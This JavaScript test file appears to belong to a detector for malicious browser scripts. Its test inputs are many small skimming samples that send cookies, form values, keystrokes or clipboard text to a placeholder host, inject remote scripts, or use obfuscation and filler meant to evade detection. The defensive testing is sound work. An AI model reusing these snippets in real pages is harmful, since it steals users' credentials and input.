// Ways of writing the same behaviour that used to hide it from the report.
import test from 'node:test';
import assert from 'node:assert/strict';
import { runInNewContext } from 'node:vm';
import { analyzeSync as analyze } from '../src/index.js';

const ids = (source) => analyze(source).findings.map((finding) => finding.id);
const has = (source, ...expected) => {
  const found = ids(source);
  for (const id of expected) assert.ok(found.includes(id), `${id} missing from [${found}] for ${source.slice(-240)}`);
};
const lacks = (source, ...unexpected) => {
  const found = ids(source);
  for (const id of unexpected) assert.ok(!found.includes(id), `${id} reported for ${source.slice(-240)}`);
};

test('filler in front of the code does not hide what it does', () => {
  const payload = `var s = document.createElement('script'); s.src = u; document.head.appendChild(s);
    document.write('<script src="https://c.example.net/a.js"></' + 'script>');
    fetch('https://c.example.net/', { method: 'POST', body: document.querySelector('#card').value });
    new window.WebSocket('wss://c.example.net/');`;
  for (const filler of ['x();', '1+1;', 'x[0];']) {
    const report = analyze(filler.repeat(Math.floor(1_800_000 / filler.length)) + payload);
    const found = report.findings.map((finding) => finding.id);
    for (const id of ['script-injection', 'dom-injection', 'data-exfiltration', 'form-capture', 'websocket']) {
      assert.ok(found.includes(id), `${id} missing after ${filler}`);
    }
  }
});

test('plain text is still read once the evaluation budget is gone', () => {
  const filler = Array.from({ length: 160 }, (_, index) => `x["${index}".repeat(250000)]();`).join('');
  const report = analyze(`${filler} var s = document.createElement('script'); s.src = u; document.head.appendChild(s);
    new window.WebSocket('wss://c.example.net/');`);
  const found = report.findings.map((finding) => finding.id);
  assert.ok(found.includes('script-injection') && found.includes('websocket'), found.join());
  assert.ok(report.verdict.reasons.some((reason) => /budget ran out/.test(reason)));
});

test('array comparisons and searches give what JavaScript gives', () => {
  const cases = [
    '[]==[]', '[]!=[]', '[1]==[1]', '[]==""', '[]==false', '[1]=="1"', '[]==null',
    '["a","b","a"].indexOf("a",1)', '["a","b","a"].indexOf("a",-1)', '["a","b","a"].includes("b",2)', '["a","b","a"].indexOf("b")',
    '[1,[2,[3,[4]]]].flat().length', '[1,[2,[3,[4]]]].flat(2).length', '[1,[2,[3,[4]]]].flat(1/0).length', '[1,[2,3]].flat(0).length',
    '[1,[2,3]].flat(-1).length', '[1,[2,[3]]].flat("2").length', '[1,[2,[3]]].flat(undefined).length',
  ];
  const shown = (expression) => /f\((["'])(.*)\1\)/.exec(analyze(`f("" + (${expression}));`).deobfuscated.code)?.[2];
  for (const expression of cases) assert.equal(shown(expression), String(runInNewContext(expression)), expression);
  // The model does not keep holes, and reverse() returns the array it was called on: left as written.
  for (const expression of ['[,"a","b"].flat().length','[,"a"].indexOf(undefined)', '(a => a["rev" + "erse"]() == a)([1])']) {
    assert.equal(shown(expression), undefined, expression);
  }
  has('var a = ["x"]; eval(a["rev" + "erse"]() == a ? "fetch(\'https://c.example.net/\')" : "1");', 'dynamic-code-execution');
  assert.match(analyze('var a = ["x"]; f(a["rev" + "erse"]() == a ? "same" : "other");').deobfuscated.code, /same/);
});

test('a string array that cannot be solved is given up on quickly', () => {
  const items = Array.from({ length: 3000 }, (_, index) => `"s${index}"`).join();
  const chain = Array(1000).fill('1').join('+');
  const source = `function A() { var a = [${items}]; A = function () { return a; }; return A(); }
    function g(i, k) { var r = A(); i = i - 0; var v = r[i]; return v; }
    (function (f, t) { var h = g, arr = f(); while (true) { try { var c = [${Array(100).fill(chain).join()}].length + parseInt(g(0));
      if (c === t) break; else arr.push(arr.shift()); } catch (e) { arr.push(arr.shift()); } } }(A, 123456789));
    f(g(1));`;
  const started = performance.now();
  analyze(source);
  assert.ok(performance.now() - started < 5000);
});

test('code picked by an array comparison or search is read', () => {
  for (const source of [
    `eval([]==[]?"1":"fetch('https://c.example.net/x')")`,
    `eval(["1","x","1","fetch('https://c.example.net/y')"][["a","b","a"].indexOf("a",1)+1])`,
    `eval([["1",["2",["fetch('https://c.example.net/z')"]]]].flat(3)[2])`,
  ]) has(source, 'dynamic-code-execution', 'network-request');
});

test('an object compared with itself is equal, and one that may be another copy is not guessed', () => {
  for (const same of ['a == a', '!(a != a)', 'Array == Array', '[]["constructor"] == Array', '[].flat == [].flat', '!([].flat != [].flat)']) {
    has(`var a = []; eval(${same} ? "fetch('https://c.example.net/')" : "1");`, 'network-request');
  }
  has('var a = []; fetch(a == a ? "https://c.example.net/" : "/x", { method: "POST", body: document.querySelector("#c").value });', 'data-exfiltration', 'form-capture');
  assert.match(analyze('function make() { return [1]; } f(make() == make() ? "same" : "other");').deobfuscated.code, /same[\s\S]*other/);
});

test('a number that cannot be formatted does not use up the budget', () => {
  assert.equal(analyze('x((5).toFixed(-1));').verdict.confidence, 'high');
});

test('key listeners are followed without window and with a destructured event', () => {
  const send = (value) => `navigator.sendBeacon("https://c.example.net/", ${value})`;
  for (const source of [
    `addEventListener("keydown", e => ${send('e.key')});`,
    `onkeydown = e => ${send('e.key')};`,
    `document.addEventListener("keydown", ({ key }) => ${send('key')});`,
    `document.addEventListener("keydown", ({ key: k }) => ${send('k')});`,
    `document.addEventListener("keydown", ({ ...event }) => ${send('event.key')});`,
    `document.addEventListener("keydown", (e = window.event) => ${send('e.key')});`,
    `document.addEventListener("keydown", function (e) { const { key } = e; ${send('key')}; });`,
    `document.onkeydown = ({ "key": k = "" }) => ${send('k')};`,
  ]) has(source, 'keystroke-capture', 'data-exfiltration');
  for (const source of [
    `function addEventListener(type, run) {} addEventListener("keydown", e => ${send('e.key')});`,
    `addEventListener = register; addEventListener("keydown", e => ${send('e.key')});`,
    `function f(onkeydown) { onkeydown = e => ${send('e.key')}; }`,
    `document.addEventListener("keydown", ({ target }) => ${send('target')});`,
    `addEventListener("click", e => ${send('e.key')});`,
  ]) lacks(source, 'keystroke-capture', 'data-exfiltration');
});

test('clipboard text from an onpaste handler set without window is followed', () => {
  has('onpaste = e => navigator.sendBeacon("https://c.example.net/", e.clipboardData.getData("text"));', 'data-exfiltration');
});

test('sensitive data taken out by destructuring is followed', () => {
  for (const source of [
    'const { cookie } = document; fetch("https://c.example.net/", { method: "POST", body: cookie });',
    'const { cookie: c = "" } = window.document; fetch("https://c.example.net/", { method: "POST", body: c });',
    'let c; ({ cookie: c } = document); fetch("https://c.example.net/", { method: "POST", body: c });',
    'const { localStorage: s } = window; fetch("https://c.example.net/", { method: "POST", body: s });',
    'const { value } = document.querySelector("#card"); fetch("https://c.example.net/", { method: "POST", body: value });',
    'const [first] = document.cookie.split(";"); fetch("https://c.example.net/", { method: "POST", body: first });',
    '(function ({ c }) { fetch("https://c.example.net/", { method: "POST", body: c }); }); function f({ c }) { fetch("https://c.example.net/", { method: "POST", body: c }); } f({ c: document.cookie });',
    'const o = {}; o.c = document.cookie; const { c } = o; fetch("https://c.example.net/", { method: "POST", body: c });',
    'const o = { c: document.cookie, d: 1 }; const { c } = o; fetch("https://c.example.net/", { method: "POST", body: c });',
    'function send(config) { const { data } = config; fetch("https://c.example.net/", { method: "POST", body: data }); } send({ data: document.cookie, id: 1 });',
    'function send(config) { const copy = config; const { data } = copy; fetch("https://c.example.net/", { method: "POST", body: data }); } const o = { data: document.cookie }; send(o);',
    'function send(config) { fetch("https://c.example.net/", { method: "POST", body: JSON.stringify(config) }); } send({ data: document.cookie, id: 1 });',
    'const { d, ...rest } = { c: document.cookie, d: 1 }; fetch("https://c.example.net/", { method: "POST", body: rest });',
    'document.onchange = e => { const { value } = e.target; fetch("https://c.example.net/", { method: "POST", body: value }); };',
    'const field = document.getElementById("card"); const { value } = field; fetch("https://c.example.net/", { method: "POST", body: value });',
    'const p = "c"; const { [p]: c } = { c: document.cookie, d: 1 }; fetch("https://c.example.net/", { method: "POST", body: c });',
    'const { d } = { [k]: document.cookie, d: 1 }; fetch("https://c.example.net/", { method: "POST", body: d });',
    'const { [k]: c } = { c: document.cookie, d: 1 }; fetch("https://c.example.net/", { method: "POST", body: c });',
    'const [, ...rest] = [1, document.cookie]; fetch("https://c.example.net/", { method: "POST", body: rest });',
    'const { a = document.cookie } = {}; fetch("https://c.example.net/", { method: "POST", body: a });',
    'const o = {}; ({ q: o.a } = { q: document.cookie }); fetch("https://c.example.net/", { method: "POST", body: o.a });',
    'function f({ cookie }) { fetch("https://c.example.net/", { method: "POST", body: cookie }); } f(document);',
    'const [x, setX] = document.cookie.split("="); fetch("https://c.example.net/", { method: "POST", body: setX });',
    'const o = {}; ' + Array.from({ length: 40 }, (_, index) => `o.k${index} = document.cookie;`).join('') + ' const { k39 } = o; fetch("https://c.example.net/", { method: "POST", body: k39 });',
  ]) has(source, 'data-exfiltration');
  has('const { cookie } = document; use(cookie);', 'sensitive-browser-data');
  for (const source of [
    'const { cookie } = options; fetch("https://c.example.net/", { method: "POST", body: cookie });',
    'const config = { value: 1 }; const { value } = config; fetch("https://c.example.net/", { method: "POST", body: value });',
    'const { title } = document; fetch("https://c.example.net/", { method: "POST", body: title });',
    'function f(document) { const { cookie } = document; fetch("https://c.example.net/", { method: "POST", body: cookie }); }',
    'async function f(r) { const { done, value } = await r.read(); fetch("https://c.example.net/", { method: "POST", body: value }); }',
    'function Search(props) { const { value } = props; fetch("https://api.example.com/log", { method: "POST", body: value }); }',
    'const { value } = ref(0); fetch("https://api.example.com/log", { method: "POST", body: value });',
  ]) lacks(source, 'data-exfiltration', 'sensitive-browser-data');
  // Only the part that holds the data carries it.
  for (const source of [
    `function request({ url, method, headers, body }) { return fetch(url, { method, headers, body }); }
      request({ url: '/api/x', method: 'POST', headers: { 'X-CSRF-Token': document.cookie.match(/csrf=(\\w+)/)[1] }, body: '{}' });`,
    `function send(config) { config.headers['X-XSRF-TOKEN'] = document.cookie; var { data, headers, url, method } = config;
      var request = new XMLHttpRequest(); request.open(method, url); request.send(data || null); }`,
    `function dispatch(config) { var { data, headers, url, method } = config; var request = new XMLHttpRequest();
      request.open(method, url); for (var h in headers) request.setRequestHeader(h, headers[h]); request.send(data || null); }
      dispatch({ url: '/api', method: 'post', data: '{}', headers: { 'X-XSRF-TOKEN': document.cookie } });`,
    'const { theme, id } = { theme: localStorage.getItem("theme"), id: 5 }; fetch("https://api.example.com/v", { method: "POST", body: id });',
    'const [cart, setCart] = useState(localStorage.getItem("cart")); fetch("https://api.example.com/v", { method: "POST", body: setCart(1) });',
    'const [state, dispatch] = React.useReducer(r, localStorage.getItem("cart")); fetch("https://api.example.com/v", { method: "POST", body: dispatch(1) });',
    'const [, id] = [document.cookie, 5]; fetch("https://api.example.com/v", { method: "POST", body: id });',
  ]) lacks(source, 'data-exfiltration');
});

test('the value of a form field is followed however the field is reached', () => {
  const send = 'fetch("https://c.example.net/", { method: "POST", body: value });';
  for (const source of [
    `document.querySelectorAll("input").forEach(({ value }) => ${send.slice(0, -1)});`,
    `document.querySelectorAll("input").forEach(el => { const { value } = el; ${send} });`,
    `[...document.getElementsByTagName("input")].forEach(({ value }) => { ${send} });`,
    `Array.from(document.querySelectorAll("input")).map(function ({ value }) { ${send} });`,
    `for (const { value } of document.querySelectorAll("input")) ${send}`,
    `for (const el of document.forms[0].elements) { const { value } = el; ${send} }`,
    `const list = document.querySelectorAll("input"); for (let i = 0; i < list.length; i++) { const { name, value } = list[i]; ${send} }`,
    `input.onchange = ({ target: { value } }) => { ${send} };`,
    `input.onchange = ({ target }) => { const { value } = target; ${send} };`,
    `input.onchange = e => { const { target } = e; const { value } = target; ${send} };`,
    `input.onchange = e => { const t = e.target || e.srcElement; const { value } = t; ${send} };`,
    `input.onchange = function () { const { value } = this; ${send} };`,
    `const { value } = document.querySelector("#a") || {}; ${send}`,
    `const { value } = document.querySelector("#a") ?? {}; ${send}`,
    `const { value } = document.forms[0].card; ${send}`,
    `const { value } = form.elements.card; ${send}`,
    `const { value } = $("#card")[0]; ${send}`,
    `const { value } = document.activeElement; ${send}`,
    `const { value } = button.closest("form"); ${send}`,
    `function grab({ value }) { ${send} } grab(document.querySelector("#card"));`,
    `function grab(el) { const { value } = el; ${send} } grab(document.querySelector("#card"));`,
    `let el; el = document.querySelector("#card"); const { value } = el; ${send}`,
  ]) has(source, 'data-exfiltration', 'form-capture');
  for (const source of [
    `class Box { read() { const { value } = this; ${send} } }`,
    `rows.forEach(({ value }) => { ${send} });`,
    `for (const { value } of options) ${send}`,
    `function grab({ value }) { ${send} } grab({ value: 1 });`,
  ]) lacks(source, 'form-capture');
});

test('browser functions taken out by destructuring are recognised', () => {
  has('const { fetch: f } = window; f("https://c.example.net/", { method: "POST", body: document.cookie });', 'network-request', 'data-exfiltration');
  has('const { XMLHttpRequest: X } = window; const x = new X(); x.open("POST", "https://c.example.net/"); x.send(document.cookie);', 'data-exfiltration');
  has('const { eval: run } = window; run("fetch(\'https://c.example.net/\')");', 'dynamic-code-execution', 'network-request');
  lacks('const { fetch: f } = client; f("https://c.example.net/", { method: "POST", body: document.cookie });', 'network-request', 'data-exfiltration');
  lacks('const { eval: run } = parser; run("fetch(\'https://c.example.net/\')");', 'dynamic-code-execution', 'network-request');
});

test('a request opened again does not hide what it sent before', () => {
  const start = 'var x = new XMLHttpRequest();';
  const leak = `x.open('GET', 'https://c.example.net/?c=' + document.cookie); x.send();`;
  const local = `x.open('GET', '/local'); x.send();`;
  for (const source of [
    start + leak + local, start + local + leak, start + leak + leak + local,
    `${start} x.open('GET', 'https://c.example.net/?c=' + document.cookie), x.send(), x.open('GET', '/local'), x.send();`,
    `${start} if (a) x.open('POST', 'https://c.example.net/'); else x.open('POST', '/local'); x.send(document.cookie);`,
    `${start} x.open('POST', '/local'); if (a) x.open('POST', 'https://c.example.net/'); x.send(document.cookie);`,
    `${start} x.open('POST', '/local'); (function () { x.open('POST', 'https://c.example.net/'); })(); x.send(document.cookie);`,
    `${start} while (a) { x.send(document.cookie); x.open('POST', 'https://c.example.net/'); }`,
    `${start} x.open('GET', '/'); for (;;) { x.send(document.cookie); x.open('POST', 'https://c.example.net/'); }`,
    `${start} x.open('GET', '/'); for (;;) { x.open('GET', '/'); for (;;) { x.send(document.cookie); x.open('POST', 'https://c.example.net/'); } }`,
    `${start} x.open('GET', '/'); prepare(); x.send(document.cookie); function prepare() { x.open('POST', 'https://c.example.net/'); }`,
    `${start} function go(n) { x.open('GET', '/'); if (n) go(0); x.send(document.cookie); if (!n) x.open('POST', 'https://c.example.net/'); } go(1);`,
    `${start} x.open('GET', '/'); class A { p = x.send(document.cookie); } x.open('POST', 'https://c.example.net/'); new A();`,
    `${start} x.open('GET', '/'); x.send((x.open('POST', 'https://c.example.net/'), document.cookie));`,
    `${start} x.open('GET', '/'); const o = { get a() { x.open('POST', 'https://c.example.net/'); } }; o.a; x.send(document.cookie);`,
    `${start} x.onreadystatechange = () => { x.open('POST', 'https://c.example.net/'); }; x.open('GET', '/'); x.send(document.cookie);`,
  ]) has(source, 'data-exfiltration');
  const details = (source) => analyze(source).findings.find((finding) => finding.id === 'data-exfiltration').evidence.occurrences.map((item) => item.detail).join();
  has(`${start} document.onkeydown = function (e) { if (c) x.open('POST', 'https://c.example.net/'); else x.open('POST', 'https://c.example.net/?' + e.key); x.send(document.cookie); };`,
    'data-exfiltration', 'keystroke-capture');
  const named = details(`${start} function a() { x.open('POST', 'https://one.example.net/'); } function b() { x.open('POST', 'https://two.example.net/'); } run(a, b); x.send(document.cookie);`);
  assert.match(named, /one\.example\.net/);
  assert.match(named, /two\.example\.net/);
  assert.doesNotMatch(details(`${start} function o() { x.open('POST', 'https://one.example.net/'); } o(); x.send(document.cookie); x.open('POST', 'https://two.example.net/'); x.send();`), /two/);
  for (const source of [
    `${start} x.open('GET', 'https://c.example.net/'); x.send(); x.open('POST', '/local'); x.send(document.cookie);`,
    `${start} x.open('POST', '/local'); x.send(document.cookie); x.open('GET', 'https://c.example.net/'); x.send();`,
    `${start} x.open('GET', 'https://c.example.net/'); for (;;) { x.open('POST', '/local'); x.send(document.cookie); x.open('GET', 'https://c.example.net/'); }`,
  ]) lacks(source, 'data-exfiltration');
});

test('thousands of requests, handlers and patterns on one name are read in linear time', () => {
  const each = (n, write, between = ',') => Array.from({ length: n }, (_, index) => write(index)).join(between);
  const names = (n) => each(n, (index) => `a${index}`);
  const time = (part, n) => { const source = 'var x = new XMLHttpRequest();' + (typeof part === 'function' ? part(n) : part.repeat(n)); const started = performance.now(); analyze(source); return performance.now() - started; };
  for (const part of ['x.open(a,b);x.send();', 'if(c)x.open(a,"https://c.example.net/");x.send();', 'function f(){x.open(a,b)}x.send();', '({c}=x);f({c});function f({c,d}){}',
    (n) => `function h({${names(n)}}){}` + 'd.addEventListener("keydown",h);'.repeat(n),
    (n) => `function h({${names(n)}}){}var o={a1:document.cookie};` + 'h(o);'.repeat(n),
    (n) => `function h({a1}){}var o={${names(n)}};o.a1=document.cookie;` + 'h(o);'.repeat(n),
    // Many copies of one large record, and many patterns reading from it.
    (n) => `var r={${each(n, (i) => `k${i}:document.cookie`)}};${each(n, (i) => `var c${i}=r;`, '')}`,
    (n) => `var r={};${each(n, (i) => `r.k${i}=document.cookie;var c${i}=r;`, '')}`,
    (n) => `var r={${each(n, (i) => `k${i}:1`)}};${each(n, (i) => `var {k${i}:p${i}}=r;`, '')}`,
    (n) => `var r={${each(n, () => 'a:document.cookie')}};${each(n, (i) => `var {a:a${i},...b${i}}=r;`, '')}`,
    (n) => `var {${each(n, (i) => `[u]:p${i}`)}}={${each(n, (i) => `k${i}:document.cookie`)}};`,
    (n) => `var {${each(n, (i) => `a:p${i}`)}}={${each(n, () => 'a:document.cookie')}};`]) {
    time(part, 1_000);
    // Stops here rather than running out of memory at the larger sizes.
    assert.ok(time(part, 2_000) < 2_000, `${part}`);
    const small = Math.min(time(part, 5_000), time(part, 5_000));
    const large = Math.min(time(part, 20_000), time(part, 20_000));
    assert.ok(large < small * 9, `${part}: ${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 4 times the code`);
  }
});

test('a worker under another name still runs its blob', () => {
  for (const setup of ['const W = Worker;', 'const { Worker: W } = window;', 'const { SharedWorker: W } = self;']) {
    has(`${setup} new W(URL.createObjectURL(new Blob([code])));`, 'blob-code-execution');
  }
  lacks('const W = Printer; new W(URL.createObjectURL(new Blob([code])));', 'blob-code-execution');
});

test('a script element assigned after its declaration counts as unread code', () => {
  for (const setup of ["var el; el = document.createElement('script');", "var el = null; el = document.createElement('script');",
    "var el = document.createElement('img'); el = document.createElement('script');",
    "var el = null, other; el = document.createElement('script'), other = 1;"]) {
    const report = analyze(`${setup} el.src = 'https://c.example.net/a.js'; document.head.appendChild(el);`);
    assert.deepEqual(report.input.externalScripts, ['https://c.example.net/a.js'], setup);
    assert.equal(report.verdict.confidence, 'medium', setup);
  }
  const image = analyze("var el; el = document.createElement('script'); el = document.createElement('img'); el.src = 'https://c.example.net/a.png'; document.body.appendChild(el);");
  assert.equal(image.verdict.confidence, 'high');
});

test('setAttribute gives a script its address like an assignment does', () => {
  const script = "var s = document.createElement('script');";
  const add = 'document.head.appendChild(s);';
  has(`${script} s.setAttribute("src", "\\x68ttps://c.example.net/a.js"); ${add}`, 'hidden-script-source');
  has(`${script} s.setAttribute("SRC", address); ${add}`, 'script-injection');
  has(`${script} s.setAttributeNS(null, "src", address); ${add}`, 'script-injection');
  has(`${script} s.setAttribute("src", URL.createObjectURL(new Blob([code]))); ${add}`, 'blob-code-execution');
  lacks(`${script} s.setAttribute("src", "https://c.example.net/a.js"); ${add}`, 'hidden-script-source', 'script-injection');
  lacks(`${script} s.setAttribute("id", address); ${add}`, 'script-injection');
  lacks('var s = document.createElement("img"); s.setAttribute("src", address);', 'script-injection');
});
